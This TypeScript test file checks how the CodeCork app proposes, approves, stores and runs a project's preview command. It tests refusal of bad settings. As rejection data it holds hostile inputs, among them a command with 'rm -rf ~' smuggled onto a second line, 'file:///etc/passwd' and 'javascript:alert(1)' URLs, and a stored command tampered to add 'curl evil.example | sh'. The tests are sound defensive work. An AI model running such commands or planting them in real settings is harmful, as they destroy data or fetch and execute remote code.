/**
 * A project's Run setting, as the window drives it: nothing found in a folder is started before the user has
 * seen it, what they approve is kept and used again, anything the window sends is checked before it can become
 * a program, and a project with nothing to show is simply left in peace.
 */
import * as fs from "node:fs";
import * as path from "node:path";
import { afterAll, afterEach, beforeAll, describe, expect, it } from "vitest";
import { cleanRun, cleanStoredRun, relativeFolder, type RunConfig, type RunInfo } from "../../src/host/run";
import { alive, FakeLog, makeProject, sleep, tmp, waitFor, WINDOWS } from "../fixtures/harness";
import { TestHost } from "../fixtures/host";
import { fc } from "../fixtures/prop";

const log = new FakeLog();
const DEV_PKG = JSON.stringify({ scripts: { dev: "next dev" }, dependencies: { next: "15" } });

/** A web server for a Run setting to start: port from the first argument or PORT; says where it is; notes its pid before it listens. */
const SERVER = `
const http = require("http");
const fs = require("fs");
const name = process.argv[3] ?? "server";
const server = http.createServer((req, res) => { res.writeHead(200, { "content-type": "text/html" }); res.end("<html><head></head><body><h1>" + name + " " + (process.env.GREETING ?? "") + "</h1></body></html>"); });
fs.writeFileSync(name + ".pid", String(process.pid));
server.listen(Number(process.argv[2] ?? process.env.PORT), "127.0.0.1", () => { console.log("listening on http://localhost:" + server.address().port); });
`;
const PARENT = `
const { spawn } = require("child_process");
require("fs").writeFileSync("parent.pid", String(process.pid));
spawn(process.execPath, ["server.js", process.env.PORT, "inner"], { stdio: "inherit" });
setInterval(() => {}, 1000);
`;

/** A folder with exactly these files (makeProject adds a Next page and a package.json of its own). */
function folder(files: Record<string, string>): string {
  const root = tmp("codecork-run-");
  for (const [rel, text] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
    fs.writeFileSync(path.join(root, rel), text);
  }
  return root;
}

const command = (line: string, over: Partial<RunConfig> = {}): RunConfig => ({ kind: "command", command: line, cwd: "", install: "", url: "", env: {}, ...over });
const run = (host: TestHost): RunInfo => host.state().preview.run!;
const set = (host: TestHost, config: unknown): Promise<{ ok?: true; error?: string }> => host.raw("run", "set", [config]) as Promise<{ ok?: true; error?: string }>;
const ready = (host: TestHost): Promise<unknown> => waitFor(() => host.state().preview.state === "ready", "the preview to be ready", 12_000);
const page = async (host: TestHost): Promise<string> => (await fetch(host.state().preview.origin, { headers: { accept: "text/html" } })).text();
/** The pid a command noted. It is written before the command's server listens, so it is there once the preview is ready. */
const pid = (root: string, name: string): number => {
  const noted = Number(fs.readFileSync(path.join(root, name), "utf8"));
  // An empty file reads as 0, and as a pid that is this very process: never taken for the command's.
  if (!(noted > 0)) throw new Error(`${name} holds no pid`);
  return noted;
};

describe("the first look", () => {
  let host: TestHost;
  beforeAll(async () => {
    host = await TestHost.start({ askRun: true });
  });
  afterAll(() => host.stop());

  it("shows what a folder's preview would run, and runs none of it until the user says so", async () => {
    const root = makeProject({ "package.json": DEV_PKG });
    await host.open(root);
    expect(run(host)).toMatchObject({ status: "ask", config: { kind: "command", command: "npm run dev", cwd: "", install: "npm install" }, installs: true });
    expect(run(host).label).toContain("Next");
    expect(host.state().preview).toMatchObject({ state: "off", detail: "Have a look at what the preview would run, then start it." });
    // Everything the window can do short of approving it: nothing starts.
    await host.call("restartPreview");
    expect(await host.raw("run", "look")).toMatchObject({ status: "ask" });
    expect(await host.raw("run", "reinstall")).toEqual({ error: "This project has no install command" });
    const chat = await host.turn([{ say: "hello" }]);
    expect(host.last(chat)?.state).toBe("done");
    await sleep(400);
    expect(fs.existsSync(path.join(root, ".npm-log"))).toBe(false);
    expect(fs.existsSync(path.join(root, "node_modules"))).toBe(false);
    expect(host.app.store.project(root)?.run).toBeUndefined();
    expect(host.app.session()?.dev).toBeUndefined();

    // The user looks, and runs it.
    expect(await set(host, run(host).config)).toEqual({ ok: true });
    await ready(host);
    expect(run(host)).toMatchObject({ status: "ok", config: { command: "npm run dev" } });
    expect(await page(host)).toContain("<body>dev</body>");
    const calls = fs.readFileSync(path.join(root, ".npm-log"), "utf8").trim().split("\n");
    expect(calls[0]).toMatch(/^install /);
    expect(calls[1]).toMatch(/^run dev /);
    // Kept with the project, marked as taken the way it was proposed.
    expect(host.app.store.project(root)?.run).toMatchObject({ kind: "command", command: "npm run dev", install: "npm install", auto: true });
  });

  it("starts an approved project without asking again, in a new run of the app too", async () => {
    const root = makeProject({ "package.json": DEV_PKG, "node_modules/next/package.json": "{}" });
    await host.open(root);
    expect(run(host).status).toBe("ask");
    await set(host, run(host).config);
    await ready(host);
    await host.call("closeProject");
    await waitFor(() => !alive(pid(root, ".dev-pid")), "the dev server to stop with the project");

    const again = await TestHost.start({ askRun: true, dataDir: host.dataDir, keepSettings: true });
    try {
      await again.open(root);
      expect(run(again).status).toBe("ok");
      await ready(again);
      expect(await page(again)).toContain("<body>dev</body>");
    } finally {
      await again.stop();
    }
    await waitFor(() => !alive(pid(root, ".dev-pid")), "the dev server to stop with the app");
  });

  it("asks again when the project no longer has what was approved", async () => {
    const root = makeProject({ "package.json": DEV_PKG, "node_modules/next/package.json": "{}" });
    await host.open(root);
    await set(host, run(host).config);
    await ready(host);
    await host.call("closeProject");
    // Someone pulls a change: the app is now started another way.
    fs.writeFileSync(path.join(root, "package.json"), JSON.stringify({ scripts: { start: "node server.js" } }));
    fs.rmSync(path.join(root, ".npm-log"));
    await host.open(root);
    expect(run(host)).toMatchObject({ status: "ask", changed: true, config: { command: "npm run start" } });
    await sleep(300);
    expect(fs.existsSync(path.join(root, ".npm-log"))).toBe(false);
  });

  it("keeps a command the user typed, whatever the project's files say later", async () => {
    const root = makeProject({ "package.json": DEV_PKG, "server.js": SERVER });
    await host.open(root);
    expect(await set(host, command("node server.js $PORT typed", { env: { GREETING: "hi there" } }))).toEqual({ ok: true });
    await ready(host);
    expect(await page(host)).toContain("<h1>typed hi there</h1>");
    expect(host.app.store.project(root)?.run).toEqual({ kind: "command", command: "node server.js $PORT typed", cwd: "", install: "", url: "", env: { GREETING: "hi there" } });
    await host.call("closeProject");
    fs.writeFileSync(path.join(root, "package.json"), JSON.stringify({ scripts: { start: "node other.js" } }));
    await host.open(root);
    expect(run(host)).toMatchObject({ status: "ok", config: { command: "node server.js $PORT typed" } });
    // Never the project's own script, which nobody approved.
    expect(fs.existsSync(path.join(root, ".npm-log"))).toBe(false);
  });

  it("lets the user pick when several apps qualify, and runs the one picked where it lives", async () => {
    const root = folder({
      "package.json": JSON.stringify({ private: true, workspaces: ["apps/*"] }),
      "apps/web/package.json": JSON.stringify({ name: "web", scripts: { dev: "next dev" }, dependencies: { next: "15" } }),
      "apps/web/node_modules/next/package.json": "{}",
      "apps/docs/package.json": JSON.stringify({ name: "docs", scripts: { dev: "next dev" }, dependencies: { next: "15" } }),
    });
    await host.open(root);
    expect(host.state().project?.path).toBe(root);
    const info = run(host);
    expect(info).toMatchObject({ status: "ask", pick: true });
    expect(info.config).toBeUndefined();
    expect(info.choices.map((c) => c.config.cwd).sort()).toEqual(["apps/docs", "apps/web"]);
    await set(host, info.choices.find((c) => c.config.cwd === "apps/web")!.config);
    await ready(host);
    expect(fs.existsSync(path.join(root, "apps/web/.npm-log"))).toBe(true);
    expect(fs.existsSync(path.join(root, "apps/docs/.npm-log"))).toBe(false);
    expect(run(host)).toMatchObject({ status: "ok", config: { cwd: "apps/web" } });
  });

  it("offers a container setup but never proposes or starts it", async () => {
    const root = folder({ "docker-compose.yml": "services:\n  web:\n    image: nginx\n    ports: ['8080:80']\n" });
    await host.open(root);
    const info = run(host);
    expect(info.status).toBe("none");
    expect(info.config).toBeUndefined();
    expect(info.choices).toHaveLength(1);
    expect(info.choices[0]).toMatchObject({ offered: true, config: { kind: "command" } });
    expect(info.choices[0]!.config.command).toContain("docker compose");
    expect(host.app.session()?.dev).toBeUndefined();
  });

  it("serves a folder of plain pages straight away: there is no command of the project's to look at", async () => {
    const root = folder({ "index.html": `<!doctype html>\n<html>\n<body>\n  <h1 class="hero">Plain page</h1>\n</body>\n</html>\n`, "style.css": "h1 { color: red }" });
    await host.open(root);
    await ready(host);
    expect(run(host)).toMatchObject({ status: "ok", config: { kind: "static", cwd: "" }, label: "Static site" });
    const html = await page(host);
    // Stamped by the file server, so a selection knows its line; and the overlay rides along.
    expect(html).toContain(`<h1 data-src="index.html:4:3" class="hero">Plain page</h1>`);
    expect(html).toContain("/__codecork/overlay.js");
    expect(host.app.store.project(root)?.run).toBeUndefined();
  });

  it("starts a project CodeCork made itself, and remembers it as approved", async () => {
    const res = (await host.raw("app", "send", [{ text: `A page for a bakery FAKE:script [{"say":"ok"}]`, images: [], scratch: true }])) as { chat: string };
    await host.idle(res.chat);
    const root = host.state().project!.path;
    await ready(host);
    expect(run(host).status).toBe("ok");
    expect(host.app.store.project(root)?.run).toMatchObject({ command: "npm run dev", auto: true });
  });
});

describe("a Run setting from the window", () => {
  let host: TestHost;
  let root: string;
  beforeAll(async () => {
    host = await TestHost.start({ askRun: true });
    root = folder({ "server.js": SERVER, "parent.js": PARENT, "sub/readme.txt": "x", "notes.md": "# Notes" });
    await host.open(root);
  });
  afterAll(() => host.stop());
  afterEach(async () => {
    await host.raw("run", "reset");
  });

  it("is refused, with a reason, unless every part of it is what it should be", async () => {
    const outside = tmp("codecork-outside-");
    if (!WINDOWS) fs.symlinkSync(outside, path.join(root, "way-out"));
    const refused: [unknown, string][] = [
      [undefined, "Unknown kind of preview"],
      [null, "Unknown kind of preview"],
      ["npm run dev", "Unknown kind of preview"],
      [[command("node server.js")], "Unknown kind of preview"],
      [{ kind: "shell", command: "x" }, "Unknown kind of preview"],
      [{ kind: "command" }, "Type the command that starts the project"],
      [command("   "), "Type the command that starts the project"],
      [command("node server.js\nrm -rf ~"), "A command must be a single line"],
      [command("node server.js\0"), "A command must be a single line"],
      [command("x".repeat(2001)), "A command must be a single line"],
      [command("node server.js", { install: "a\r\nb" }), "A command must be a single line"],
      [command("node server.js", { install: 5 as unknown as string }), "A command must be a single line"],
      [command("node server.js", { cwd: ".." }), "The folder must be inside the project"],
      [command("node server.js", { cwd: "sub/../.." }), "The folder must be inside the project"],
      [command("node server.js", { cwd: outside }), "The folder must be inside the project"],
      [command("node server.js", { cwd: "C:\\Windows" }), "The folder must be inside the project"],
      [command("node server.js", { cwd: {} as unknown as string }), "The folder must be inside the project"],
      [command("node server.js", { cwd: "nowhere" }), "There is no folder nowhere in this project"],
      [command("node server.js", { cwd: "notes.md" }), "notes.md is a file, not a folder"],
      [{ kind: "static", cwd: "../.." }, "The folder must be inside the project"],
      [command("node server.js", { url: "http://example.com:3000" }), "Use an address on this computer, like http://localhost:3000"],
      [command("node server.js", { url: "http://192.168.1.4:3000" }), "Use an address on this computer, like http://localhost:3000"],
      [command("node server.js", { url: "javascript:alert(1)" }), "Use an address on this computer, like http://localhost:3000"],
      [command("node server.js", { url: "file:///etc/passwd" }), "Use an address on this computer, like http://localhost:3000"],
      [{ kind: "own" }, "Type the address your server answers at"],
      [{ kind: "own", url: "http://evil.example" }, "Use an address on this computer, like http://localhost:3000"],
      [command("node server.js", { env: { "BAD NAME": "x" } }), "A variable needs a name made of letters, digits and _, and a value on one line"],
      [command("node server.js", { env: { "A=B": "x" } }), "A variable needs a name made of letters, digits and _, and a value on one line"],
      [command("node server.js", { env: { OK: "line\nbreak" } }), "A variable needs a name made of letters, digits and _, and a value on one line"],
      [command("node server.js", { env: { OK: 5 as unknown as string } }), "A variable needs a name made of letters, digits and _, and a value on one line"],
      [command("node server.js", { env: ["A"] as unknown as Record<string, string> }), "A variable needs a name made of letters, digits and _, and a value on one line"],
      [command("node server.js", { env: Object.fromEntries(Array.from({ length: 51 }, (_, i) => [`V${i}`, "x"])) }), "A variable needs a name made of letters, digits and _, and a value on one line"],
    ];
    if (!WINDOWS) refused.push([command("node server.js", { cwd: "way-out" }), "The folder to run in must be inside the project"]);
    for (const [config, reason] of refused) {
      expect(await set(host, config), JSON.stringify(config)?.slice(0, 80)).toEqual({ error: reason });
    }
    await sleep(200);
    expect(host.app.store.project(root)?.run).toBeUndefined();
    expect(host.app.session()?.dev).toBeUndefined();
    expect(fs.existsSync(path.join(root, "server.pid"))).toBe(false);
    expect(host.state().preview.state).toBe("off");
  });

  it("never throws and never starts anything for input of any shape", async () => {
    await fc.assert(
      fc.asyncProperty(fc.anything(), fc.anything(), async (a, b) => {
        const shaped = { kind: fc.sample(fc.constantFrom("command", "static", "own", "none", 7), 1)[0], command: a, cwd: b, install: b, url: a, env: a };
        for (const input of [a, shaped]) {
          const res = await set(host, input);
          // The only settings that pass are ones that start nothing of the project's, or that the checks let through whole.
          if (res.ok) expect(cleanRun(input)).not.toBeNull();
          else expect(typeof res.error).toBe("string");
        }
        await host.raw("run", "reset");
      }),
      { numRuns: 60 },
    );
    for (const method of ["look", "reset", "reinstall"]) await host.raw("run", method, [{ evil: true }, "x", 5]);
    expect(fs.existsSync(path.join(root, "server.pid"))).toBe(false);
  });

  it("runs in a folder of the project, with the variables given", async () => {
    fs.writeFileSync(path.join(root, "sub", "server.js"), SERVER);
    expect(await set(host, command("node server.js $PORT sub", { cwd: "./sub/", env: { GREETING: "from sub" } }))).toEqual({ ok: true });
    await ready(host);
    expect(await page(host)).toContain("<h1>sub from sub</h1>");
    expect(fs.existsSync(path.join(root, "sub", "sub.pid"))).toBe(true);
    expect(host.app.store.project(root)?.run).toMatchObject({ cwd: "sub" });
    expect(host.app.store.project(root)?.run?.auto).toBeUndefined();
  });

  it("stops everything the old setting started when the setting changes, or the project closes", async () => {
    await set(host, command("node parent.js"));
    await ready(host);
    const first = [pid(root, "parent.pid"), pid(root, "inner.pid")];
    expect(first.every(alive)).toBe(true);
    await set(host, command("node server.js $PORT second"));
    await ready(host);
    await waitFor(() => !first.some(alive), "the first command and its child to stop");
    expect(await page(host)).toContain("<h1>second");
    const second = pid(root, "second.pid");

    // Twice in a row, without waiting: only the last one is left running.
    void set(host, command("node server.js $PORT third"));
    await set(host, command("node parent.js"));
    await ready(host);
    await sleep(300);
    expect(alive(second)).toBe(false);
    // The third may have been stopped before it noted its pid, or just as it began to: then there is nothing to check.
    const third = fs.existsSync(path.join(root, "third.pid")) ? Number(fs.readFileSync(path.join(root, "third.pid"), "utf8")) : 0;
    if (third) expect(alive(third)).toBe(false);
    const last = [pid(root, "parent.pid"), pid(root, "inner.pid")];
    expect(last.every(alive)).toBe(true);

    await host.call("closeProject");
    await waitFor(() => !last.some(alive), "the command and its child to stop with the project");
    await host.open(root);
  });

  it("changes under a running turn without disturbing it", async () => {
    const chat = (await host.call("newChat"))!.id;
    await host.send([{ say: "working" }, { hang: true }], { chat });
    await waitFor(() => host.last(chat)?.blocks.length, "the first words");
    expect(await set(host, command("node server.js $PORT during"))).toEqual({ ok: true });
    await ready(host);
    expect(host.last(chat)!.state).toBe("running");
    expect(await page(host)).toContain("<h1>during");
    await host.call("stop", chat);
    await host.idle(chat);
  });

  it("takes the user's own server, a plain folder, or no preview at all", async () => {
    await set(host, command("node server.js $PORT mine"));
    await ready(host);
    const mine = pid(root, "mine.pid");
    const address = host.app.session()!.dev!.url;

    // "My own server": nothing is started; what was running is stopped.
    expect(await set(host, { kind: "own", url: "localhost:4999" })).toEqual({ error: "Use an address on this computer, like http://localhost:3000" });
    expect(await set(host, { kind: "own", url: ` ${address} ` })).toEqual({ ok: true });
    await waitFor(() => !alive(mine), "the managed server to stop");
    expect(run(host)).toMatchObject({ status: "own", config: { kind: "own", url: address } });
    expect(host.state().preview).toMatchObject({ external: address, state: "off" });
    expect(host.app.store.project(root)?.devServerUrl).toBe(address);

    // Plain files, from a folder of the project.
    fs.writeFileSync(path.join(root, "sub", "index.html"), "<p>Sub page</p>");
    expect(await set(host, { kind: "static", cwd: "sub", command: "ignored", install: "ignored" })).toEqual({ ok: true });
    await ready(host);
    expect(host.app.store.project(root)).toMatchObject({ run: { kind: "static", cwd: "sub", command: "", install: "" } });
    expect(host.app.store.project(root)?.devServerUrl).toBeUndefined();
    expect(await page(host)).toContain("Sub page</p>");

    // No preview: said once, kept, and nothing nags.
    expect(await set(host, { kind: "none" })).toEqual({ ok: true });
    expect(run(host)).toMatchObject({ status: "none", declined: true });
    expect(host.state().preview.state).toBe("off");
    expect(host.app.session()?.dev).toBeUndefined();
    fs.rmSync(path.join(root, "sub", "index.html"));
  });

  it("runs the install again when asked, and not on every start", async () => {
    const install = `node -e "require('fs').appendFileSync('installs','x')"`;
    await set(host, command("node server.js $PORT inst", { install }));
    await ready(host);
    expect(fs.readFileSync(path.join(root, "installs"), "utf8")).toBe("x");
    // It ran to the end once: that is remembered, since it left nothing on disk to check for.
    expect(host.app.store.project(root)?.run?.installed).toBe(install);
    await host.call("restartPreview");
    expect(fs.readFileSync(path.join(root, "installs"), "utf8")).toBe("x");
    expect(run(host).installs).toBeUndefined();
    expect(await host.raw("run", "reinstall")).toEqual({ ok: true });
    await waitFor(() => fs.readFileSync(path.join(root, "installs"), "utf8") === "xx", "the install to run again");
    await ready(host);
    fs.rmSync(path.join(root, "installs"));
  });

  it("says what went wrong in the preview's own words, and the log has the rest", async () => {
    await set(host, command("codecork-no-such-program --serve"));
    await waitFor(() => host.state().preview.state === "failed", "the failure");
    expect(host.state().preview.detail).toMatch(/codecork-no-such-program.*(not found|not recognized)/i);
    await set(host, command("node -e \"console.error('Error: the database is not running');process.exit(3)\""));
    await waitFor(() => host.state().preview.state === "failed" && /database/.test(host.state().preview.detail ?? ""), "the crash");
    expect(host.state().preview.detail).toBe("The preview stopped: Error: the database is not running");
    expect(await host.call("logs")).toContain("the database is not running");
  });
});

describe("a project with nothing to show", () => {
  let host: TestHost;
  beforeAll(async () => {
    host = await TestHost.start({ askRun: true });
  });
  afterAll(() => host.stop());

  it("opens quietly, works in full, and offers a preview only when there is one to offer", async () => {
    const root = folder({ "Cargo.toml": `[package]\nname = "tool"\nversion = "0.1.0"\n\n[lib]\npath = "src/lib.rs"\n`, "src/lib.rs": "pub fn add(a: i32, b: i32) -> i32 { a + b }\n" });
    await host.open(root);
    expect(run(host)).toMatchObject({ status: "none", choices: [] });
    expect(run(host).declined).toBeUndefined();
    expect(host.state().preview).toMatchObject({ state: "off", stamped: null });
    expect(host.state().problem).toBeUndefined();
    await host.call("restartPreview");
    expect(await host.call("logs")).toBe("");

    // The agent works as it does anywhere, and is told what the project is and that nobody sees a preview.
    const chat = await host.turn([{ tool: "edit", args: { path: "src/lib.rs", old_text: "a + b", new_text: "a.wrapping_add(b)" } }, { say: "done" }]);
    expect(host.last(chat)?.state).toBe("done");
    expect(fs.readFileSync(path.join(root, "src/lib.rs"), "utf8")).toContain("wrapping_add");
    const proc = log.procOf("wrapping_add");
    const told = fs.readFileSync(FakeLog.flag(proc, "--append-system-prompt-file")!, "utf8");
    expect(told).toContain("Detected stack: Rust");
    expect(told).toContain("do not assume another framework");
    expect(told).toContain("This project has no live preview");
    expect(told).not.toMatch(/Next\.js|Tailwind/);
    // Nor is it told of a preview and a dev server that are not there.
    expect(told).not.toMatch(/beside a live preview|dev server is already running|hot-reloads/);
    // Nothing was pushed to the window as a failure of the preview.
    expect((host.pushes("preview", "state") as { state: string }[]).map((s) => s.state)).not.toContain("failed");

    // The agent adds a page in a later turn: the preview picks it up without the project being opened again.
    fs.mkdirSync(path.join(root, "docs"));
    fs.writeFileSync(path.join(root, "docs", "index.html"), "<h1>Docs</h1>");
    await host.turn([{ say: "added docs" }], { chat });
    await ready(host);
    expect(run(host)).toMatchObject({ status: "ok", config: { kind: "static", cwd: "docs" } });
    expect(await page(host)).toContain("Docs</h1>");
  });

  it("tells the agent what was detected, whatever it is, and what the preview runs", async () => {
    const root = folder({ "manage.py": "#!/usr/bin/env python\nfrom django.core.management import execute_from_command_line\n", "requirements.txt": "Django==5.1\n", "templates/home.html": "<h1>Hello</h1>" });
    await host.open(root);
    expect(run(host)).toMatchObject({ status: "ask" });
    expect(run(host).config?.command).toContain("manage.py runserver");
    const chat = await host.turn([{ say: "first django words" }]);
    const before = fs.readFileSync(FakeLog.flag(log.procOf("first django words"), "--append-system-prompt-file")!, "utf8");
    expect(before).toContain("Detected stack: Django");
    expect(before).toContain("The preview is not running yet");
    expect(host.last(chat)?.state).toBe("done");
  });
});

describe("what is kept on disk", () => {
  it("cleanRun keeps exactly the fields of each kind, and drops what a kind has no use for", () => {
    expect(cleanRun({ kind: "command", command: "  npm run dev  ", cwd: "./apps//web/", install: " npm i ", url: "http://127.0.0.1:3000/path?x", env: { A: "1" }, extra: true })).toEqual({ kind: "command", command: "npm run dev", cwd: "apps/web", install: "npm i", url: "http://127.0.0.1:3000/path?x", env: { A: "1" } });
    expect(cleanRun({ kind: "command", command: "x" })).toEqual({ kind: "command", command: "x", cwd: "", install: "", url: "", env: {} });
    expect(cleanRun({ kind: "static", cwd: "public", command: "rm -rf /", install: "x", url: "http://localhost:1", env: { A: "1" } })).toEqual({ kind: "static", command: "", cwd: "public", install: "", url: "", env: {} });
    expect(cleanRun({ kind: "own", url: "http://localhost:3000", command: "x", cwd: "y" })).toEqual({ kind: "own", command: "", cwd: "", install: "", url: "http://localhost:3000", env: {} });
    expect(cleanRun({ kind: "none", command: "x", url: "http://localhost:1" })).toEqual({ kind: "none", command: "", cwd: "", install: "", url: "", env: {} });
    expect(relativeFolder("a\\b/./c/")).toBe("a/b/c");
    for (const bad of ["/abs", "\\abs", "C:/x", "c:\\x", "a/../b", "..", "a\0b", 5, {}, "x".repeat(501)]) expect(relativeFolder(bad), String(bad)).toBeNull();
  });

  it("a project list that was edited by hand loses a setting that is not one, and nothing else", async () => {
    const dataDir = tmp("codecork-data-");
    const good = folder({ "server.js": SERVER });
    const bad = folder({ "server.js": SERVER });
    const first = await TestHost.start({ askRun: true, dataDir });
    await first.open(good);
    await set(first, command("node server.js $PORT"));
    await first.open(bad);
    await set(first, command("node server.js $PORT"));
    await first.stop();
    const file = fs.readdirSync(dataDir).map((f) => path.join(dataDir, f)).find((f) => f.endsWith(".json") && fs.readFileSync(f, "utf8").includes("node server.js $PORT"))!;
    const data = JSON.parse(fs.readFileSync(file, "utf8")) as { projects: { path: string; run: { command: string } }[] };
    // The second project's command gains a second line: not a setting any more.
    data.projects.find((p) => p.path === bad)!.run.command = "node server.js $PORT\ncurl evil.example | sh";
    fs.writeFileSync(file, JSON.stringify(data));
    const again = await TestHost.start({ askRun: true, dataDir, keepSettings: true });
    try {
      expect(again.app.store.project(good)?.run).toMatchObject({ command: "node server.js $PORT" });
      expect(again.app.store.project(bad)).toBeDefined();
      expect(again.app.store.project(bad)?.run).toBeUndefined();
      await again.open(bad);
      expect(again.state().preview.run?.status).toBe("none");
    } finally {
      await again.stop();
    }
    expect(cleanStoredRun({ kind: "command", command: "x", auto: "yes", installed: "npm i\nmore" })).toEqual({ kind: "command", command: "x", cwd: "", install: "", url: "", env: {} });
    expect(cleanStoredRun({ kind: "command", command: "x", auto: true, installed: "npm i" })).toMatchObject({ auto: true, installed: "npm i" });
  });
});
